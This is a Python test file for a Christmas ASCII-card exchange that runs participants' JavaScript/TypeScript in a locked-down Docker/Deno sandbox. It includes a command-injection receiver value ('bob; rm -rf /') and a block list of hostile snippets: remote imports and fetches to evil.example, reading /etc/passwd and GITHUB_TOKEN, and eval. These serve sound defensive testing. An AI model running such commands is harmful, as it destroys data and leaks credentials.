"""Unit & integration tests for SantaCode 2026 unified JS/TS Deno+Docker -> auto-sized PNG pipeline."""

from __future__ import annotations

import datetime
import json
import re
import sys
import tempfile
import unittest
from pathlib import Path

from PIL import Image

REPO_ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(REPO_ROOT / "2026" / "challenge"))
sys.path.insert(0, str(REPO_ROOT / "2026" / "engine"))
sys.path.insert(0, str(REPO_ROOT / "2026" / "tools"))

from ascii_renderer import (  # noqa: E402
    _compute_ui_scale,
    _wrap_text,
    build_official_backup_ascii,
    export_responsive_card_variants,
    render_ascii_card_png,
)
from ascii_spec import CardMeta, parse_ascii_grid  # noqa: E402
from exchange_2026 import rerender_existing_exchange, run_exchange  # noqa: E402
from image_to_ascii import build_card_js, image_to_ascii_lines  # noqa: E402
from runner_2026 import build_docker_deno_cmd, run_card_code  # noqa: E402
from validator import screen_source_code, validate_code_file, validate_submission_dir  # noqa: E402


class TestSantaCode2026JsTsSandbox(unittest.TestCase):
    def test_example_santa_card_js_executes_personalizes_and_renders_png(self) -> None:
        example_dir = REPO_ROOT / "2026" / "submissions" / "example-santa"
        ok, bundle, errors = validate_submission_dir(example_dir, receiver_id="kaohsiung-dev")
        self.assertTrue(ok, f"Expected example-santa/card.js to pass, got: {errors}")
        assert bundle is not None and bundle.ascii_grid is not None
        self.assertIn("@kaohsiung-dev", bundle.rendered_stdout)
        self.assertIn("@kaohsiung-dev", bundle.meta.to_message)
        with tempfile.TemporaryDirectory() as td:
            out_png = Path(td) / "card.png"
            render_ascii_card_png(bundle.ascii_grid, bundle.meta, "example-santa", "kaohsiung-dev", out_png)
            with Image.open(out_png) as img:
                # example-santa outputs 78 cols x 28 rows -> width = 78*12 + 64 = 1000;
                # height grows dynamically to fit two-tier wrapped footer without truncation.
                self.assertEqual(img.width, 1000)
                self.assertGreaterEqual(img.height, 72 + 28 * 20 + 56)

    def test_typescript_card_ts_also_executes_cleanly(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            user_dir = Path(td) / "ts-dev"
            user_dir.mkdir()
            (user_dir / "card.ts").write_text(
                (
                    'const to: string = ((globalThis as any).Deno?.args?.[0] ?? (globalThis as any).process?.argv?.[2]) || "friend";\n'
                    'console.log("---");\n'
                    'console.log(\'title: "TypeScript 聖誕樹"\');\n'
                    'console.log(`to_message: "Happy Holidays @${to}!"`);\n'
                    'console.log(\'theme: "terminal"\');\n'
                    'console.log("---");\n'
                    'const rows: string[] = ["   *", "  /|\\\\", " /_|_\\\\"];\n'
                    'for (const r of rows) console.log(r);\n'
                ),
                encoding="utf-8",
            )
            ok, bundle, errs = validate_submission_dir(user_dir, receiver_id="alice")
            self.assertTrue(ok, f"Expected card.ts to pass, got: {errs}")
            assert bundle is not None
            self.assertIn("@alice", bundle.meta.to_message)

    def test_docker_deno_command_has_full_hardening_flags(self) -> None:
        cmd = build_docker_deno_cmd(Path("/tmp/alice/card.js"), "bob; rm -rf /")
        cmd_str = " ".join(cmd)
        for required in (
            "--network=none",
            "--read-only",
            "--cap-drop=ALL",
            "--security-opt=no-new-privileges",
            "--pids-limit=64",
            "--memory=128m",
            "--user 65534:65534",
            "denoland/deno:alpine",
            "--no-prompt",
            "--no-config",
            "--no-remote",
            "--no-npm",
        ):
            self.assertIn(required, cmd_str, f"Missing hardening flag: {required}")
        # Must NEVER grant any Deno permissions!
        self.assertNotIn("--allow-", cmd_str)
        # Receiver CLI arg must be sanitized (no shell/path metacharacters)
        self.assertEqual(cmd[-1], "bobrm-rf")

    def test_static_screen_blocks_dangerous_imports_and_apis(self) -> None:
        bad_snippets = [
            'import x from "https://evil.example/a.js";',
            'import x from "npm:chalk";',
            'import fs from "node:fs";',
            'const fs = require("fs");',
            'await fetch("https://evil.example");',
            'Deno.readTextFileSync("/etc/passwd");',
            'console.log(Deno.env.get("GITHUB_TOKEN"));',
            'eval("1+1");',
        ]
        for snippet in bad_snippets:
            findings = screen_source_code(snippet)
            self.assertTrue(len(findings) > 0, f"Static screen failed to block: {snippet}")

    def test_runtime_sandbox_blocks_infinite_loop_timeout(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            card_js = Path(td) / "card.js"
            card_js.write_text("while (true) {}\n", encoding="utf-8")
            res = run_card_code(card_js, receiver_id="alice", timeout_sec=1.0)
            self.assertFalse(res.ok)
            self.assertIn("timed out", res.error.lower())

    def test_ascii_spec_allows_arbitrary_width_and_height_and_renders_auto_sized_png(self) -> None:
        large_grid, errs = parse_ascii_grid("\n".join(["X" * 120] * 45))
        self.assertEqual(errs, [])
        self.assertEqual(len(large_grid), 45)
        self.assertEqual(len(large_grid[0]), 120)

        small_grid, errs = parse_ascii_grid("\n".join(["*****"] * 3))
        self.assertEqual(errs, [])
        self.assertEqual(len(small_grid), 3)
        self.assertEqual(len(small_grid[0]), 5)

        with tempfile.TemporaryDirectory() as td:
            large_png = Path(td) / "large.png"
            render_ascii_card_png(large_grid, CardMeta(title="Large Card"), "alice", "bob", large_png)
            with Image.open(large_png) as img:
                # > 1200px wide triggers proportional chrome scaling (Plan D)
                self.assertGreater(img.width, 120 * 12 + 64)
                self.assertGreater(img.height, 72 + 45 * 20 + 56)

            small_png = Path(td) / "small.png"
            render_ascii_card_png(small_grid, CardMeta(title="Tiny Card"), "alice", "bob", small_png)
            with Image.open(small_png) as img:
                self.assertEqual(img.width, 640)
                self.assertGreaterEqual(img.height, 288)

    def test_ascii_spec_rejects_tabs_and_non_ascii(self) -> None:
        _, errs = parse_ascii_grid("Hello\tWorld 聖誕樹\n")
        self.assertTrue(any("Tab" in e for e in errs))
        self.assertTrue(any("non-ASCII" in e for e in errs))

    def test_ansi_24bit_truecolor_counts_only_visible_width(self) -> None:
        line = "".join(f"\x1b[38;2;{i*3 % 256};180;90m#\x1b[0m" for i in range(80))
        grid, errs = parse_ascii_grid(line)
        self.assertEqual(errs, [])
        self.assertEqual(len(grid), 1)
        self.assertEqual(len(grid[0]), 80)
        self.assertEqual(grid[0][10].fg, (30, 180, 90))

    def test_validator_rejects_disallowed_files_dual_files_and_subdirs(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            user_dir = Path(td) / "alice"
            user_dir.mkdir()
            valid_js = 'console.log("  *\\n /|\\\\");\n'
            (user_dir / "card.js").write_text(valid_js, encoding="utf-8")

            # Cannot submit both card.js and card.ts
            (user_dir / "card.ts").write_text(valid_js, encoding="utf-8")
            ok, _, errs = validate_submission_dir(user_dir)
            self.assertFalse(ok)
            self.assertTrue(any("only ONE code file" in e for e in errs))
            (user_dir / "card.ts").unlink()

            # Static card.txt is disallowed now (must submit JS/TS code!)
            (user_dir / "card.txt").write_text("  *\n", encoding="utf-8")
            ok, _, errs = validate_submission_dir(user_dir)
            self.assertFalse(ok)
            self.assertTrue(any("Disallowed file 'card.txt'" in e for e in errs))
            (user_dir / "card.txt").unlink()

            # Subdirectories disallowed
            (user_dir / "nested").mkdir()
            ok, _, errs = validate_submission_dir(user_dir)
            self.assertFalse(ok)
            self.assertTrue(any("Subdirectories" in e for e in errs))

    def test_image_to_ascii_emits_runnable_card_js_and_png(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            src_img = td_path / "sample.png"
            img = Image.new("RGB", (320, 240), (15, 30, 60))
            for y in range(60, 200):
                for x in range(160 - (y - 60) // 2, 160 + (y - 60) // 2):
                    img.putpixel((x, y), (40, 210, 90))
            img.save(src_img)

            body = image_to_ascii_lines(src_img, cols=100, rows=40, color_mode="ansi16")
            js_code = build_card_js(body, title="高雄聖誕樹", to_message="Merry Christmas!", theme="midnight")
            card_js = td_path / "card.js"
            card_js.write_text(js_code, encoding="utf-8")

            ok, bundle, errs = validate_code_file(card_js, receiver_id="bob")
            self.assertTrue(ok, f"Generated card.js failed validation: {errs}")
            assert bundle is not None and bundle.ascii_grid is not None
            self.assertIn("@bob", bundle.meta.to_message)
            out_png = td_path / "rendered.png"
            render_ascii_card_png(bundle.ascii_grid, bundle.meta, "alice", "bob", out_png)
            with Image.open(out_png) as rendered:
                # 100 cols -> base_w = 1264 (> 1200), so Plan D chrome scaling expands margins slightly
                self.assertGreaterEqual(rendered.width, 100 * 12 + 64)
                self.assertGreaterEqual(rendered.height, 72 + 40 * 20 + 56)

    def test_event_config_deadline_is_2026_12_24_2359_taipei(self) -> None:
        cfg = (REPO_ROOT / "config" / "event.yml").read_text(encoding="utf-8")
        dl_match = re.search(r'submission_deadline:\s*"([^"]+)"', cfg)
        self.assertIsNotNone(dl_match)
        assert dl_match is not None
        deadline = datetime.datetime.fromisoformat(dl_match.group(1))
        self.assertEqual((deadline.year, deadline.month, deadline.day, deadline.hour, deadline.minute), (2026, 12, 24, 23, 59))
        self.assertEqual(deadline.utcoffset(), datetime.timedelta(hours=8))

    def test_backup_ascii_card_is_always_spec_valid(self) -> None:
        raw = build_official_backup_ascii("alice", "bob", "BACKUP TEST")
        grid, errs = parse_ascii_grid(raw)
        self.assertEqual(errs, [])
        self.assertGreaterEqual(len(grid), 1)

    def test_exchange_end_to_end_personalizes_and_guards_broken_code(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            subs = root / "submissions"
            gifts = root / "received_gifts"
            docs_cards = root / "docs_cards"
            manifest = root / "cards.json"
            issue_md = root / "final_issue_body.md"

            # Alice: valid generative card.js outputting 100x36 (beyond old 80x32 limit)
            (subs / "alice").mkdir(parents=True)
            (subs / "alice" / "card.js").write_text(
                (
                    'const to = (globalThis.Deno?.args?.[0] ?? globalThis.process?.argv?.[2]) || "friend";\n'
                    'console.log("---\\ntitle: \\"Alice JS Card\\"\\nto_message: \\"Hi @" + to + "!\\"\\ntheme: \\"terminal\\"\\n---");\n'
                    'for (let i = 0; i < 35; i++) console.log("#".repeat(100));\n'
                    'console.log(("To @" + to).padEnd(100, "."));\n'
                ),
                encoding="utf-8",
            )

            # Bob: valid TypeScript card.ts with ANSI color
            (subs / "bob").mkdir(parents=True)
            (subs / "bob" / "card.ts").write_text(
                (
                    'const to: string = ((globalThis as any).Deno?.args?.[0] ?? (globalThis as any).process?.argv?.[2]) || "friend";\n'
                    'console.log("---\\ntitle: \\"Bob TS Card\\"\\nto_message: \\"Merry XMas @" + to + "!\\"\\ntheme: \\"gold\\"\\n---");\n'
                    'console.log("\\x1b[93m   *\\x1b[0m\\n\\x1b[92m  /|\\\\\\x1b[0m");\n'
                ),
                encoding="utf-8",
            )

            # Carol: broken runtime script -> must gracefully deliver backup card without aborting exchange
            (subs / "carol").mkdir(parents=True)
            (subs / "carol" / "card.js").write_text('throw new Error("boom");\n', encoding="utf-8")

            rc = run_exchange(
                submissions_dir=subs,
                gifts_root=gifts,
                docs_cards_root=docs_cards,
                docs_manifest_path=manifest,
                issue_body_path=issue_md,
            )
            self.assertEqual(rc, 0)

            data = json.loads(manifest.read_text(encoding="utf-8"))
            self.assertEqual(data["status"], "exchanged")
            self.assertEqual(data["participantCount"], 3)
            by_sender = {c["sender"]: c for c in data["cards"]}

            for c in data["cards"]:
                self.assertNotEqual(c["sender"], c["receiver"])
                png_path = docs_cards / c["receiver"] / "card.png"
                self.assertTrue(png_path.exists())
                with Image.open(png_path) as img:
                    self.assertEqual(img.size, (c["imageWidth"], c["imageHeight"]))
                txt_path = docs_cards / c["receiver"] / "card.txt"
                gift_txt_path = gifts / c["receiver"] / "card.txt"
                self.assertTrue(txt_path.exists())
                self.assertTrue(gift_txt_path.exists())
                self.assertEqual(c["asciiTextPath"], f"cards/{c['receiver']}/card.txt")
                plain_txt = txt_path.read_text(encoding="utf-8")
                self.assertNotIn("\x1b", plain_txt)
                self.assertGreater(len(plain_txt.strip()), 0)
                self.assertIn(c["codeFile"], c["sourceCodeUrl"])

            self.assertEqual(by_sender["alice"]["status"], "Success")
            self.assertGreaterEqual(by_sender["alice"]["imageWidth"], 1264)
            self.assertGreaterEqual(by_sender["alice"]["imageHeight"], 848)
            self.assertTrue(by_sender["alice"]["thumbImagePath"].endswith("card-thumb.webp"))
            self.assertLessEqual(by_sender["alice"]["thumbWidth"], 720)
            self.assertIn(f"@{by_sender['alice']['receiver']}", by_sender["alice"]["toMessage"])
            self.assertEqual(by_sender["bob"]["status"], "Success")
            self.assertEqual(by_sender["bob"]["codeFile"], "card.ts")
            self.assertEqual(by_sender["carol"]["status"], "Fallback")

            issue_text = issue_md.read_text(encoding="utf-8")
            self.assertIn("Deno 斷網沙盒", issue_text)
            self.assertIn("💻 原始碼", issue_text)
            self.assertIn("workshop.html", issue_text)
            self.assertIn("Nano Banana 3", issue_text)
            self.assertIn("不強制", issue_text)
            self.assertIn("文轉圖", issue_text)

    def test_2026_workshop_pages_and_links_exist(self) -> None:
        workshop_html = (REPO_ROOT / "docs" / "2026" / "workshop.html").read_text(encoding="utf-8")
        workshop_js = (REPO_ROOT / "docs" / "2026" / "workshop.js").read_text(encoding="utf-8")
        index_html = (REPO_ROOT / "docs" / "2026" / "index.html").read_text(encoding="utf-8")
        script_js = (REPO_ROOT / "docs" / "2026" / "script.js").read_text(encoding="utf-8")

        for content in (workshop_html, workshop_js, index_html):
            self.assertIn("agent-platform/studio", content)
        for content in (workshop_html, workshop_js):
            self.assertIn("gemini-nano-banana-3", content)
        self.assertIn("ws-ascii", workshop_html)
        self.assertIn("card.txt", workshop_js)
        self.assertIn("文轉圖", workshop_js)
        self.assertIn("workshop.html", index_html)
        self.assertIn("workshop.html", script_js)
        self.assertIn("Gemini Platform Studio", script_js)
        self.assertIn("card.txt", script_js)
        self.assertIn("文轉圖", script_js)

    def test_2026_advanced_parallax_section_faq_sync_and_plan_relocation(self) -> None:
        workshop_html = (REPO_ROOT / "docs" / "2026" / "workshop.html").read_text(encoding="utf-8")
        workshop_js = (REPO_ROOT / "docs" / "2026" / "workshop.js").read_text(encoding="utf-8")
        tutorial_html = (REPO_ROOT / "2026" / "workshop-guide" / "nanobanana3-tutorial.html").read_text(
            encoding="utf-8"
        )

        # Advanced optional section in docs/2026/workshop.html
        for token in (
            'id="advanced-parallax"',
            "google-gemini/demolab",
            "nano-banana-parallax",
            "Google AI Pro",
            "Node.js 22+",
            "GEMINI_API_KEY",
            'id="copy-prompt-adv-1"',
            'id="prompt-code-adv-1"',
            'id="copy-prompt-adv-2"',
            'id="prompt-code-adv-2"',
        ):
            self.assertIn(token, workshop_html)

        # Hero section must not add an extra anchor link to #advanced-parallax
        hero_match = re.search(r'<header class="hero workshop-hero">.*?</header>', workshop_html, re.DOTALL)
        self.assertIsNotNone(hero_match)
        assert hero_match is not None
        self.assertNotIn("#advanced-parallax", hero_match.group(0))

        # Static FAQ ws_faq3_a must be aligned with workshop.js (agent-platform URL)
        faq3_match = re.search(r'data-i18n="ws_faq3_a">(.*?)</p>', workshop_html, re.DOTALL)
        self.assertIsNotNone(faq3_match)
        assert faq3_match is not None
        self.assertIn("console.cloud.google.com/agent-platform/studio/multimodal", faq3_match.group(1))

        # Both new copy buttons, safe clipboard fallback, dynamic nav offset, and initial hash alignment must be wired in workshop.js & style.css
        style_css = (REPO_ROOT / "docs" / "2026" / "style.css").read_text(encoding="utf-8")
        self.assertIn("--nav-scroll-offset", style_css)
        self.assertIn("copy-prompt-adv-1", workshop_js)
        self.assertIn("copy-prompt-adv-2", workshop_js)
        self.assertIn("copyTextSafe", workshop_js)
        self.assertIn("execCommand('copy')", workshop_js)
        self.assertIn("syncNavScrollOffset", workshop_js)
        self.assertIn("initInitialHashAlignment", workshop_js)
        self.assertIn("back_forward", workshop_js)
        self.assertIn("scrollIntoView", workshop_js)

        # Offline presenter tutorial must include synchronized advanced section and valid relative paths
        for token in (
            'id="step-9"',
            'href="#step-9"',
            "google-gemini/demolab",
            "nano-banana-parallax",
            "Node.js 22+",
            "GEMINI_API_KEY",
            'id="copy-adv1-btn"',
            'id="copy-adv2-btn"',
            "--presenter-scroll-offset",
            "back_forward",
            'href="../../docs/2026/workshop.html"',
            'src="../../docs/2026/demo-ascii-1024x768.png"',
        ):
            self.assertIn(token, tutorial_html)
        self.assertNotIn('"../docs/2026/', tutorial_html)

        # Prompt 1 and Prompt 2 must remain byte-for-byte identical between web and offline guides
        import html as html_mod

        for ws_id, tut_id in (("prompt-code-adv-1", "teach-prompt-adv1"), ("prompt-code-adv-2", "teach-prompt-adv2")):
            ws_m = re.search(rf'<code[^>]*\bid="{ws_id}"[^>]*>(.*?)</code>', workshop_html, re.DOTALL)
            tut_m = re.search(rf'<pre[^>]*\bid="{tut_id}"[^>]*>(.*?)</pre>', tutorial_html, re.DOTALL)
            self.assertIsNotNone(ws_m)
            self.assertIsNotNone(tut_m)
            assert ws_m is not None and tut_m is not None
            self.assertEqual(html_mod.unescape(ws_m.group(1)), html_mod.unescape(tut_m.group(1)))

        # implementation_plan.md relocated out of docs/ and sanitized
        self.assertFalse((REPO_ROOT / "docs" / "2026" / "implementation_plan.md").exists())
        moved_plan = REPO_ROOT / "2026" / "workshop-guide" / "implementation_plan.md"
        self.assertTrue(moved_plan.exists())
        plan_text = moved_plan.read_text(encoding="utf-8")
        self.assertNotIn("/Users/", plan_text)
        self.assertIn("~/.gemini/config/plugins/demolab/skills/nano-banana-parallax/scripts", plan_text)

    def test_wrap_text_and_two_tier_footer_avoid_truncation(self) -> None:
        from PIL import ImageDraw, ImageFont

        draw = ImageDraw.Draw(Image.new("RGB", (1, 1)))
        font = ImageFont.load_default()
        long_msg = (
            "Merry Christmas @willy08wu07! 祝你 2027 build 一次過、PR 秒 merge、"
            "Your capsule contains a blessing from Mant0u sensei."
        )
        lines = _wrap_text(draw, long_msg, font, 160)
        self.assertGreater(len(lines), 1)
        joined = "".join(lines)
        self.assertNotIn("…", joined)
        for line in lines:
            self.assertLessEqual(draw.textlength(line, font=font), 160)

        # Narrow card with long greeting must grow taller than same grid with short greeting
        grid, errs = parse_ascii_grid("  *\n /|\\ \n/__|__\\")
        self.assertEqual(errs, [])
        with tempfile.TemporaryDirectory() as td:
            short_png = Path(td) / "short.png"
            long_png = Path(td) / "long.png"
            render_ascii_card_png(grid, CardMeta(title="T", to_message="Hi!"), "a", "b", short_png)
            render_ascii_card_png(grid, CardMeta(title="T", to_message=long_msg * 1), "a", "b", long_png)
            with Image.open(short_png) as s_im, Image.open(long_png) as l_im:
                self.assertEqual(s_im.width, 640)
                self.assertEqual(l_im.width, 640)
                self.assertGreater(l_im.height, s_im.height)

    def test_ui_scale_and_responsive_webp_variants(self) -> None:
        self.assertEqual(_compute_ui_scale(640), 1.0)
        self.assertEqual(_compute_ui_scale(1200), 1.0)
        self.assertGreater(_compute_ui_scale(4096), 2.5)
        self.assertEqual(_compute_ui_scale(9999), 3.0)

        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            # Large image -> distinct thumb (720w) and preview (1440w)
            big_png = td_path / "big.png"
            Image.new("RGB", (2000, 1000), (12, 24, 36)).save(big_png)
            out_big = td_path / "out_big"
            big_v = export_responsive_card_variants(big_png, out_big)
            self.assertEqual((big_v["thumbWidth"], big_v["thumbHeight"]), (720, 360))
            self.assertEqual((big_v["previewWidth"], big_v["previewHeight"]), (1440, 720))
            self.assertEqual(big_v["thumbFile"], "card-thumb.webp")
            self.assertEqual(big_v["previewFile"], "card-preview.webp")
            self.assertTrue((out_big / "card-thumb.webp").exists())
            self.assertTrue((out_big / "card-preview.webp").exists())

            # Small image (<= 720w) -> reuses card-thumb.webp as preview
            sm_png = td_path / "sm.png"
            Image.new("RGB", (640, 320), (12, 24, 36)).save(sm_png)
            out_sm = td_path / "out_sm"
            sm_v = export_responsive_card_variants(sm_png, out_sm)
            self.assertEqual((sm_v["thumbWidth"], sm_v["thumbHeight"]), (640, 320))
            self.assertEqual((sm_v["previewWidth"], sm_v["previewHeight"]), (640, 320))
            self.assertEqual(sm_v["previewFile"], "card-thumb.webp")
            self.assertFalse((out_sm / "card-preview.webp").exists())

    def test_rerender_existing_exchange_preserves_pairings_and_metadata(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            gifts = root / "received_gifts"
            docs_cards = root / "docs_cards"
            manifest_path = root / "cards.json"

            # Prepare saved stdout and gift markdown
            r_dir = gifts / "bob"
            r_dir.mkdir(parents=True)
            saved_stdout = (
                "---\n"
                'title: "Preserved Card"\n'
                'to_message: "Merry Christmas @bob!"\n'
                'theme: "midnight"\n'
                "---\n"
                "  *\n /|\\\n"
            )
            (r_dir / "from_alice_output.txt").write_text(saved_stdout, encoding="utf-8")
            (r_dir / "gift_from_alice.md").write_text("### 🖼️ ASCII 聖誕賀卡（640×288 PNG）\n", encoding="utf-8")

            original_manifest = {
                "year": 2026,
                "eventDate": "2026-12-25",
                "language": "JavaScript / TypeScript (Deno)",
                "status": "exchanged",
                "exchangedAt": "2026-12-25T11:34:31Z",
                "participantCount": 1,
                "cards": [
                    {
                        "receiver": "bob",
                        "sender": "alice",
                        "title": "Preserved Card",
                        "codeFile": "card.js",
                        "theme": "midnight",
                        "toMessage": "Merry Christmas @bob!",
                        "status": "Success",
                        "asciiImagePath": "cards/bob/card.png",
                        "asciiTextPath": "cards/bob/card.txt",
                        "imageWidth": 640,
                        "imageHeight": 288,
                        "repoUrl": "https://example.com/repo/bob",
                        "sourceCodeUrl": "https://example.com/src/alice",
                    }
                ],
            }
            manifest_path.write_text(json.dumps(original_manifest, ensure_ascii=False, indent=2), encoding="utf-8")

            rc = rerender_existing_exchange(gifts, docs_cards, manifest_path)
            self.assertEqual(rc, 0)

            updated = json.loads(manifest_path.read_text(encoding="utf-8"))
            self.assertEqual(updated["exchangedAt"], original_manifest["exchangedAt"])
            c_old = original_manifest["cards"][0]
            c_new = updated["cards"][0]
            for key in (
                "receiver",
                "sender",
                "title",
                "codeFile",
                "theme",
                "toMessage",
                "status",
                "asciiImagePath",
                "asciiTextPath",
                "repoUrl",
                "sourceCodeUrl",
            ):
                self.assertEqual(c_new[key], c_old[key])
            self.assertTrue((docs_cards / "bob" / "card.png").exists())
            self.assertTrue((docs_cards / "bob" / "card-thumb.webp").exists())
            self.assertEqual(
                (r_dir / "from_alice_output.txt").read_text(encoding="utf-8"),
                saved_stdout,
            )


if __name__ == "__main__":
    unittest.main()
